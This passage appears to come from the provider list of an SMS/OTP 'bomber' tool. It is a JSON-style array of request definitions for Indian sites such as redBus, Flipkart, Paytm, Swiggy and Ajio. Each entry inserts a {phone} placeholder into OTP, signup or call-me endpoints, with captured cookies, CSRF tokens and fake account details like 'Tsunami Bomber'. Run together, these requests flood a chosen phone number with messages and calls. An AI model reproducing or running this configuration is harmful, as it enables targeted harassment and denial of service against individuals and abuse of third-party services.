      "url": "https://m.redbus.in/api/getOtp?number={phone}&cc=91&whatsAppOpted=undefined",
      "headers": {
        "Host": "m.redbus.in",
        "accept": "application/json, text/plain, */*",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.redbus.in/preregister",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "AMP_TOKEN=%24NOT_FOUND; _gat_UA-9782412-15=1; onetap=1; _dc_gtm_UA-9782412-15=1; tvc_user_type=new; _gid=GA1.3.911062439.1600782905; _ga=GA1.3.459788617.1600782905; tvc_session_alive_bus=1; tvc_smc_bus=google / organic / (not set); browserDetailLogged=true; selectedCurrency=INR; language=en; currency=INR; country=IND; country_ISO=IN; rbuuid=34f1a330-fcdb-11ea-84eb-b392e9686117"
      },
      "phone_format": "raw"
    },
    {
      "name": "Careers360",
      "method": "POST",
      "url": "https://www.careers360.com/ajax/no-cache/user/otp-send",
      "headers": {
        "Host": "www.careers360.com",
        "Connection": "keep-alive",
        "Content-Length": "49",
        "Accept": "*/*",
        "X-CSRFToken": "9tKY96jb358WKiZBMwhz2EcranwljWDbxdqrQCnvqQWXNGbIvtfEQQLCbrzA8ssj",
        "X-Requested-With": "XMLHttpRequest",
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; vivo 1818) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": "https://www.careers360.com",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.careers360.com/user/otp-verify/101e8d6e591af6688f640eee08f5a5f8?destination=&click_location=header&google_success=header",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "_gcl_au=1.1.1168325424.1600579108; WZRK_G=4584ba1e8345400d92392a88464c9183; __asc=ce35392c174a9f2fbe2f2c29a0c; __auc=ce35392c174a9f2fbe2f2c29a0c; _ga=GA1.2.1646044729.1600579108; _gid=GA1.2.365026440.1600579108; _fbp=fb.1.1600579107930.1446075664; dataLayer_=Home Pages; csrftoken=RI5TGK7tuZdkJjVNzu3lRdSeRcztdtYqfsLmngbNRK1lMH7Uir1qFprpSgCI2ZNy; _omappvp=RIeaJ0pgkcvqwRygRT8VTxJ6PrpnRvze6xwTpZBXztsuBXhgRV5OIU97g9s0DivdxwVAHM0DF1teulefRfsK0wCo2MRjp325; G_ENABLED_IDPS=google; _dc_gtm_UA-46098128-1=1; _omappvs=1600579353765; WZRK_S_654-ZZ4-5Z5Z=%7B%22p%22%3A5%2C%22s%22%3A1600579103%2C%22t%22%3A1600579356%7D"
      },
      "data": {
        "_raw": "mobile_number={phone}&method=call&uid=12692588"
      },
      "phone_format": "raw"
    },
    {
      "name": "Coolwinks",
      "method": "GET",
      "url": "https://api.coolwinks.com/api/accounts/is_already_registered/?username={phone}",
      "headers": {
        "Host": "api.coolwinks.com",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "x-user-agent": "Mozilla/5.0 (Linux; Android 10; vivo 1818) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36 CWUA/msite/0/",
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; vivo 1818) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Origin": "https://www.coolwinks.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.coolwinks.com/",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "phone_format": "raw"
    },
    {
      "name": "Cansell",
      "method": "POST",
      "url": "https://webapi.cansell.in/api/User/SignUp",
      "headers": {
        "Host": "webapi.cansell.in",
        "Connection": "keep-alive",
        "Content-Length": "103",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; vivo 1818) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Content-Type": "application/json;charset=UTF-8",
        "Origin": "https://m.cansell.in",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://m.cansell.in/register",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "name": "Uwusjsj",
        "surname": "wjeshs",
        "email": "hsjs@gmail.com",
        "phone": "{phone}",
        "password": "eeeeee"
      },
      "phone_format": "raw"
    },
    {
      "name": "Gaana",
      "method": "POST",
      "url": "https://jsso1.indiatimes.com/sso/crossapp/identity/native/registerOnlyMobile",
      "headers": {
        "appVersion": "8.9.0",
        "CONTENT_TYPE": "application/json",
        "channel": "gaana.com",
        "tgid": "j9qcq0z2ur4llq2a58qqmag2",
        "sdkVersion": "1.0",
        "appVersionCode": "933",
        "deviceId": "j9qcq0z2ur4llq2a58qqmag2",
        "platform": "android",
        "sdkVersionCode": "1",
        "Content-Type": "application/json; charset=utf-8",
        "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 8.1.0; CPH1909 Build/O11019)",
        "Host": "jsso1.indiatimes.com",
        "Connection": "Keep-Alive",
        "Accept-Encoding": "gzip",
        "Cookie": "bm_sz=3185FA3CAAAF8BF3058604B10A671B95~YAAQ1Y0sMTkMfql0AQAAlUo4qwliHs15jkMexu1aNjEN8flD/z5LtSgQGynujCg13M4JSO4ngtKZ0upFyNBCQ7S0uzz118OjWhFVgf58p0Nm9h2GwqTJ6JQdKEEL+X3CzGTsv1rq/VFRAda6LCAWN456iJIhY0YTqPKFsRnVsKN4e5wY0RPTA7t0jCSPuyzFIEn3; _abck=815544E3DE0B9D20C0579C4BDD367BC8~-1~YAAQ1Y0sMToMfql0AQAAlUo4qwREAoH9ULlj0dvHMO+x8J1BtAjNeouGQsG9yzY5n8wdltMClCjNw81OTfwcAV/sFBz8BKBqtNcY8NqWE9Qxpu79nALy06xH2PUU0f2QUM3U8L1KYEuHRByl+07NOj5l8/ndZlP1k06L3GCL9ndWnryiFTQhrnhan0uBbzJIcgcgOf57TqwC5RJwlJCC8j+BeZq0FG1ISubR8UJoa1n3NCYSjCvvW0UDN/haWIAxDbNclqOFxx6dIeUhFx1IbypgQGsktxMWS1WMKGThxrQRJJV2FG8hDgDOXE3LpA==~-1~-1~-1"
      },
      "data": {
        "mobile": "91-{phone}"
      },
      "phone_format": "91-"
    },
    {
      "name": "Flipkart_1",
      "method": "POST",
      "url": "https://1.rome.api.flipkart.com/1/action/view",
      "headers": {
        "Host": "1.rome.api.flipkart.com",
        "Connection": "keep-alive",
        "Content-Length": "338",
        "x-user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5FKUA/msite/0.0.3/msite/Mobile",
        "Origin": "https://www.flipkart.com",
        "User-Agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json",
        "Accept": "*/*",
        "Referer": "https://www.flipkart.com/login?ret=%2F%3Faffid%3Dsiteplug%26affExtParam1%3De2f29ff2e3dd9e65eb9e419d30dc8135&entryPage=HOMEPAGE_HEADER_ACCOUNT&sourceContext=DEFAULT",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US",
        "Cookie": "T=BR%3Ackfcu8grn0xqvyyvwni4yxp6o.1600711394531; vh=632; vw=360; dpr=2; AMCVS_17EB401053DAF4840A490D4C%40AdobeOrg=1; AMCV_17EB401053DAF4840A490D4C%40AdobeOrg=-227196251%7CMCIDTS%7C18527%7CMCMID%7C76403100668224989248663375062116515669%7CMCAAMLH-1601316203%7C12%7CMCAAMB-1601316203%7C6G1ynYcLPuiQxYZrsz_pkqfLG9yMXBpb2zX5dvJdYQJzPXImdj0y%7CMCOPTOUT-1600718605s%7CNONE%7CMCAID%7CNONE; s_cc=true; S=d1t14P0w/Pz8/Pz8/P3MSPyJaPxDnS+xX3DDqgNzmvw1zqm7YyImq0FXfp+hM4pKH58SFBsLxvXQ+P8Cz8lO4CyVM5w==; SN=VI40F03BF14E7C4B628CD08259542FE831.TOKC0B6874C268A424DB5DCA004325C0C2F.1600711730.LO; gpv_pn=LOGIN_V4_MOBILE; gpv_pn_t=dynamic; s_sq=flipkart-mob-web%3D%2526pid%253DLOGIN_V4_MOBILE%2526pidt%253D1%2526oid%253Dfunctiongr%252528%252529%25257B%25257D%2526oidt%253D2%2526ot%253DSUBMIT"
      },
      "data": {
        "actionRequestContext": {
          "type": "LOGIN_IDENTITY_VERIFY",
          "loginIdPrefix": "+91",
          "loginId": "{phone}",
          "clientQueryParamMap": {
            "ret": "/?affid=siteplug&affExtParam1=e2f29ff2e3dd9e65eb9e419d30dc8135",
            "entryPage": "HOMEPAGE_HEADER_ACCOUNT"
          },
          "loginType": "MOBILE",
          "verificationType": "OTP",
          "screenName": "LOGIN_V4_MOBILE",
          "sourceContext": "DEFAULT"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "Flipkart_2",
      "method": "GET",
      "url": "https://img1a.flixcart.com/batman-returns/batman-returns/p/images/logo_lite-cbb357.png",
      "headers": {
        "Host": "img1a.flixcart.com",
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "Accept": "*/*",
        "Referer": "https://www.flipkart.com/login/verify?type=mobile&verificationType=otp&loginIdentifier={phone}&loginIdentifierPrefix=%2B91&sourceContext=default&ret=%2F%3Faffid%3Dsiteplug%26affExtParam1%3De2f29ff2e3dd9e65eb9e419d30dc8135&entryPage=HOMEPAGE_HEADER_ACCOUNT&supportedAuthenticationTypes=password&churned=false",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US"
      },
      "phone_format": "raw"
    },
    {
      "name": "Ullu",
      "method": "POST",
      "url": "https://ullu.app/ulluCore/api/v1/otp/sendRegisterOTP?mobileNumber={phone}",
      "headers": {
        "Host": "ullu.app",
        "content-length": "0",
        "accept": "application/json, text/plain, */*",
        "origin": "https://ullu.app",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "referer": "https://ullu.app/",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "_fbp=fb.1.1600715934726.1447032121; __stripe_sid=5807554c-54bc-45e8-a9c9-29ed36e779f298c41e; __stripe_mid=61958e5d-6e35-476d-8b25-35de8dc0e55bcd3559; G_ENABLED_IDPS=google; _gat_gtag_UA_126575807_1=1; _gid=GA1.2.1612551927.1600715932; _ga=GA1.2.1941258238.1600715932"
      },
      "data": {},
      "phone_format": "raw"
    },
    {
      "name": "Paytm",
      "method": "POST",
      "url": "https://accounts.paytm.com/v2/api/register",
      "headers": {
        "Host": "accounts.paytm.com",
        "Connection": "keep-alive",
        "Content-Length": "286",
        "Accept": "application/json, text/plain, */*",
        "Origin": "https://accounts.paytm.com",
        "User-Agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "Content-Type": "application/json",
        "Referer": "https://accounts.paytm.com/oauth2/authorize?theme=mp-html5&redirect_uri=https%3A%2F%2Fpaytm.com%2Fv1%2Fapi%2Fauthresponse&is_verification_excluded=false&client_id=paytm-web-secure&type=web_server&scope=paytm&response_type=code",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US",
        "Cookie": "bm_sz=C3DEDDABBCB6E76563706756F75C11A7~YAAQBI0sMQ9J0rF0AQAAGNwhsgl73OX8RyMOLhj4W4LXhRtHX9U2K/AmO1VYDUmLW4gKfOdtR6XWEvHUYoU5UgAAQvJTf6Sb3UmpjG/PLkwpri7ZHjCfMjgxXPOzqIRU/gLju9kAH/6dZZHPqy+tMFHhwx62ajcy3Ga1X0zO8Jjnp3Wxy2hK/7HgIEOI1CM=; bm_mi=540981F9F36D1544FEC97D099B53B53D~p9uVoaZIXMR5xK6k5lSZoJ/3FerRdOYvIPl3Hn6tTBoGwEWGZR4jeCKPVbtwXVlGmFHvYY1G6wP+yQDVir7OWEiF6RTg+3WjZ+h8KHg99TpIiJi1ELxBbguW7K0wNAjN5VCLGt1iv/pQ49j9HFjqvjKe9FHmY2NlmCFBLJSIT9el5s6QFmKkKGIT8mdtyhYqax1l6+LumeKZ3VsYeaIwv/6qYy0u9SWYHZpGh8guJDzPKM4s+dhSMTgdm3UEC4KBG51HKVHzPDlsM4fL5+e6GWyM0gkk4DqNJIcCnTwlRCU=; ak_bmsc=F8EAD94DECE07AE1EFE40A9582B5CF2D312C8D04FD5C00006DFE685F77272D3B~plcGUGZxShuIGFCeOpP68aJwg4G4r/YvFYehnveWSNhVfiGee+U1CtEXU9456Id8di6ewHICFCeUqW8BtrM3De/1nkvdeDht3qvcnG7IGkECYuMTRfK0Jhnvq+P+AVzphXerowqtTahsCY8ftXm4nUJG6n7ivFRBPNg9Xivi3rJp/aUE9fRdFtjhpDDD6201sRJnAKI7EKgBc9oTc+pW6Wfi2qW6b0tOgdDtEpGN90Ndfoll3whyTScdjCnQgeXCJC; _abck=45A4857E6B593E42F78976A08356DD9F~0~YAAQBI0sMddJ0rF0AQAA6O4hsgQPQwGVxJ7H6HN5HdNhBLY3VAskkFvejjgx6FJ/4r760cOUSDmU20pVbrc5F7utD7+WHcMoE9XXkM94FULZ64FbH4b/FJQRa7C0tMpZZvGGhhEmD7hmbpeYm/+DSi0aYcnkoD/VUQxVrPRVC9ayrUw++SusmU0pYuxAaHvlgo7+yw7cIdgebFyTTnRMDW/rNXC6FIZb5Iq7vIRIH4WAdd9C6EcL0tYmktTXaRK52+c0XfrpjtfjAfYVeq8YUWILROIOTUp3VBOYt23O5KnuFqpdjpROswkNKNCBJrLDwf/3A2dH~-1~||-1||~-1; returning_usr=1; bm_sv=DA28E6771684381F7602D33009AD7A67~cDaMe2LqH5njmD8wD8YJSs3oXzmH2Dd+n088p+XrJ5zVS+oDLveaBbMu9cIqQh31CGrdQ03246dyOUebPadurlP2lI3SMSTM7gwc/qHpzEJqxsgFYE3JmF1u8UJpEX5nAAQUtbG4gPS0nvQhx9ebVmw2Yx3+1ZIRMVJPOfAT89U="
      },
      "data": {
        "email": "",
        "mobile": "{phone}",
        "loginPassword": "Pura@1090",
        "csrfToken": "f7ea628c-91a2-5f14-82ca-6f7eee295b1d",
        "redirectUri": "https://paytm.com/v1/api/authresponse",
        "clientId": "paytm-web-secure",
        "scope": "paytm",
        "state": "",
        "responseType": "code",
        "theme": "mp-html5",
        "dob_agreement": True
      },
      "phone_format": "raw"
    },
    {
      "name": "Ogonn",
      "method": "POST",
      "url": "https://ogonn.in/otp",
      "headers": {
        "Host": "ogonn.in",
        "content-length": "65",
        "accept": "application/json, text/javascript, */*; q=0.01",
        "origin": "https://ogonn.in",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "referer": "https://ogonn.in/login",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "laravel_session=eyJpdiI6Ik9UWFwvZzlxdEozVk5ITmZGYnhQM1F3PT0iLCJ2YWx1ZSI6IituT2hPUDd0eWFhdHI2RFNjRk9GXC91Vk9DOXRaV295TzFrc041ZnAwNjNuaEJSZkxaU0JzN2FvbXNxVzA1S2trIiwibWFjIjoiMTU4YjdmYzFkMzZiNTdkMjhjZDA3MGY2YjllNTcxMzMwODU3ZjQ5ZGY2NTcyMzE5ZDhlNWFlMjNhZjc3MWYyOCJ9; XSRF-TOKEN=eyJpdiI6IkVWVEMrUW80TU1rc2U1R1pza1E2b1E9PSIsInZhbHVlIjoidWxPYUxYamtqaVh2QVFjNzlsVlZadHE2TG5VWlVPalwvN0xmTDJcLzFJSzBSaTFvSisxZmxnVmZrb20rdkQ5UkE3IiwibWFjIjoiOTZiZTA1MmM1ZTZhY2Q2NGNkYjAwOTBjZmUzMTJlNzNmNGVmMzgxYzU5ZmZhODc3ZmJkZWMwZmRjNjk4N2UxYSJ9; _fbp=fb.1.1600717201907.1836998376"
      },
      "data": {
        "_raw": "_token=I10LMVWBAN1c30T8SbgVHHvlKFTgTU1iFTm7hlfl&mobile={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "AakashDigital_1",
      "method": "POST",
      "url": "https://digital.aakash.ac.in/mkt-signup-otp-verify",
      "headers": {
        "Host": "digital.aakash.ac.in",
        "content-length": "30",
        "accept": "*/*",
        "origin": "https://digital.aakash.ac.in",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "referer": "https://digital.aakash.ac.in/online-courses?utm_source=Google_Search&utm_medium=Paid&utm_content=Online_Classes_GS&utm_campaign=Srch_Generic_GS_Exact_2020_Rxm&utm_term=online%20study%20courses&gclid=EAIaIQobChMIvouozor76wIVMcEWBR1y6QeAEAAYASAAEgKbQPD_BwE",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "_co_session_active=1; _gac_UA-132222061-1=1.1600720006.EAIaIQobChMIvouozor76wIVMcEWBR1y6QeAEAAYASAAEgKbQPD_BwE; _gid=GA1.3.1265004790.1600719997; _ga=GA1.3.1759859626.1600719997; _fbp=fb.2.1600720004859.138019050; _gat_UA-132222061-1=1; _gac_UA-132222061-1=1.1600719997.EAIaIQobChMIvouozor76wIVMcEWBR1y6QeAEAAYASAAEgKbQPD_BwE; _gid=GA1.4.1265004790.1600719997; _ga=GA1.4.1759859626.1600719997; AWSALB=72X09cOjNjRUWWCFBkPfC4pzIxNDaf7UOluGPLojxXMlbny21JQrAgsBxD2kPx47rLJscBQ4+YLSLds2TCR7ltut261umPg7FUh1IBCt4tCi8kjCQIzPem5vmWxd"
      },
      "data": {
        "_raw": "&mobileval={phone}&otp=6230"
      },
      "phone_format": "raw"
    },
    {
      "name": "Swiggy",
      "method": "POST",
      "url": "https://www.swiggy.com/mapi/auth/signup",
      "headers": {
        "Host": "www.swiggy.com",
        "content-length": "172",
        "origin": "https://www.swiggy.com",
        "__fetch_req__": "true",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json",
        "accept": "*/*",
        "referer": "https://www.swiggy.com/auth/register",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "_gid=GA1.2.1062400057.1600721785; _ga=GA1.2.933128931.1600721785; __cf_bm=49fd023d2de2dcc513416b86f346ef849ff78965-1600721801-1800-AffpoGFA9y2uIXnuTnsdWLAvACoa7Yoi0Atoa5go3TwGhcCaro5zMawagaz/3h6h+magOo4GhTCbVieffp6NXM0=; _device_id=becf3981-4f8f-41e0-b3dd-3188b909ae13; afUserId=e5d4b7d4-1473-4953-8dd8-7db0c6a7c614-p; __cfduid=d4953510590027eff3cccf0ec29bd40121600721785; AMP_TOKEN=%24NOT_FOUND; _gcl_au=1.1.1262278937.1600721784; _sid=p6q1ed4e-90a6-4c83-b56b-f1af071a0b17; _guest_tid=ac1bb2e7-f54c-45cb-8a69-5ebd7b6706f5; __SW=bcBBQ8mXgTrUPE0YKx8A44dDIVVH5UoB"
      },
      "data": {
        "name": "dbdbdbd",
        "email": "tsunami@gmail.com",
        "password": "sndndndbdj283jsbsbs",
        "referral_code": "",
        "mobile": "{phone}",
        "_csrf": "jK7JY3E9u8xJ-1Q_DUwsGnPDhccbB4rGz0dKIbfk"
      },
      "phone_format": "raw"
    },
    {
      "name": "Limeroad",
      "method": "POST",
      "url": "https://www.limeroad.com/auth/get_uuid_v2?ajax=true&ret=https://www.limeroad.com/myaccount/orders?ajax=true&mobileOnly=false&doAction=",
      "headers": {
        "Host": "www.limeroad.com",
        "content-length": "101",
        "origin": "https://www.limeroad.com",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/x-www-form-urlencoded",
        "accept": "*/*",
        "referer": "https://www.limeroad.com/feed_nup_v1?feed_kyc=true&gender=Men",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "locale=hi; lrVr=v2; AWSALB=Aum/5hkqPnGDduYS/RwPuH4NMlb8KsEWzmAcaduTtaaRrPdqiZ76xnnTdzuLPupgFMK3xXY3uJH4GgYj9V5wN9MLnEwGPNy2LdlaCycYQQSBcBOfEaMI5VsVlx3/; testCookie=v2; deviceHeight=632; deviceWidth=360; gender=M; duid=e9e7b3ffb31375ea608dc18f9da4e98c; _session_id=e2b24a146c5a10f5f7abf753786a12d9; nH=1; newCssOpt=v1; _ruid=9a0ef1da-cd58-4e5e-a326-09c0e757be5a; jr_token=true%3F%3F7b529cb3-c933-43cf-9ec1-360139c2d56e%3F%3Fjoulroad%3F%3F8fe37c95-270b-4a92-81f9-2a8d684cac66%3F%3FGuest; a_n_u_a=1"
      },
      "data": {
        "_raw": "utf8=%E2%9C%93&authenticity_token=6686Dtpby7plpvjXr5%2Fe8oyPdiQ3Weta9Y9ydzSRP64%3D&user_id={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Cilory",
      "method": "POST",
      "url": "https://www.cilory.com/app/w/auth/soft",
      "headers": {
        "Host": "www.cilory.com",
        "content-length": "23",
        "accept": "application/json",
        "origin": "https://www.cilory.com",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json;charset=UTF-8",
        "referer": "https://www.cilory.com/authentication?back=%2Fmy-account",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
        "cookie": "2ceb3d353e9c50fe7a9dad32e9e13b2a=IlS0K5pquXDrkAGJ4KMhpPkViw5v6JpcBK%2Fo0kMH8Ac3xz8xhstQoj6kxqf98nqjdK6C3J1P%2FvinTLjgm6uYZUF1S0sA8eCOQ%2F4zan%2BdtjQ%3D123456; _fbp=fb.1.1600749694805.191445483; _gcl_aw=GCL.1600749692.EAIaIQobChMIkorHyvj76wIVVqWWCh1XDQ-UEAQYCSABEgJce_D_BwE; _gat_gtag_UA_18030761_1=1; _gac_UA-18030761-1=1.1600749692.EAIaIQobChMIkorHyvj76wIVVqWWCh1XDQ-UEAQYCSABEgJce_D_BwE; _gid=GA1.2.468416282.1600749692; _ga=GA1.2.2135791951.1600749692"
      },
      "data": {
        "mobile": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Ajio_1",
      "method": "POST",
      "url": "https://login.web.ajio.com/api/auth/accountCheck",
      "headers": {
        "Host": "login.web.ajio.com",
        "Connection": "keep-alive",
        "Content-Length": "36",
        "accept": "application/json",
        "Origin": "https://www.ajio.com",
        "User-Agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json",
        "Referer": "https://www.ajio.com/signup?referrer=/my-account/",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US",
        "Cookie": "FirstPage=Tue Sep 22 2020 10:56:22 GMT+0530 (IST); cdigiMrkt=utm_source%3A%7Cutm_medium%3A%7Cdevice%3Amobile%7Cexpires%3AThu%2C%2022%20Oct%202020%2005%3A26%3A29%20GMT%7C; _fp=3bb177293be711354c411930e1c5a87b; _ga=GA1.2.741522456.1600752380; _gid=GA1.2.1110829528.1600752380; _gac_UA-68002030-1=1.1600752389.EAIaIQobChMI6MWt_YL86wIVQZ_CCh13KwoHEAQYDiABEgI94vD_BwE; V=201; TS01fe4249=01ef61aed0002976a57b4d1bb8abc432bc6065f29099a472ea7f37800ed6f0344eaca4aeb95e747321704d1b608a74c8f71e11dd2f0a7ed84c45017f54a62bb31323cfbeb7; uI=9519874704; TS017df282=01ef61aed045c87a16cd6397e020723e2c6b61f0afebf7d3ac273bcf3b708d4fd2ce15171afb2a7cac64409db30eb76abe89effe8a046fd375ed2169ab7af96233a02f1c21; WZRK_G=ab70e1057e5e479ba540650bf8aa228a; WZRK_S_48K-4R4-K84Z=%7B%22p%22%3A6%2C%22s%22%3A1600752384%2C%22t%22%3A1600752586%7D; sessionStatus=true|undefined; cto_bundle=m71QbF9GWENqWWJaJTJCVWtlNUFVNzAydUNTYnk4VXkzYm9NdzdkbTJQeUEzWWlzQUxtMiUyQnVYWjVWaFlXT2g1bDVlNXNhdUVROTdBR2ZNb2JwJTJCZHhZRUs4SEolMkZRQVVMemtkdWo2QzNyV09wVVFrVDZsYU1DYTAyMk1pdlhLeWM0T3hWQmdrcjNaNjNqcUFTdGhwZ1Z6cWZwQVQyUSUzRCUzRA; _fbp=fb.1.1600752385516.1674349488"
      },
      "data": {
        "emailId": "tsunami@gmail.com"
      },
      "phone_format": "raw"
    },
    {
      "name": "Ajio_2",
      "method": "POST",
      "url": "https://login.web.ajio.com/api/auth/signupSendOTP",
      "headers": {
        "Host": "login.web.ajio.com",
        "Connection": "keep-alive",
        "Content-Length": "158",
        "accept": "application/json",
        "Origin": "https://www.ajio.com",
        "User-Agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json",
        "Referer": "https://www.ajio.com/signup?referrer=/my-account/",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US"
      },
      "data": {
        "firstName": "Tsunami Bomber",
        "login": "tsunami@gmail.com",
        "password": "kd34646@3131nxnxn",
        "genderType": "",
        "mobileNumber": "{phone}",
        "requestType": "SENDOTP"
      },
      "phone_format": "raw"
    },
    {
      "name": "AakashDigital_2",
      "method": "POST",
      "url": "https://digital.aakash.ac.in/signup-otp-verify",
      "headers": {
        "Host": "digital.aakash.ac.in",
        "content-length": "21",
        "accept": "*/*",
        "origin": "https://digital.aakash.ac.in",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "referer": "https://digital.aakash.ac.in/user/register",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US",
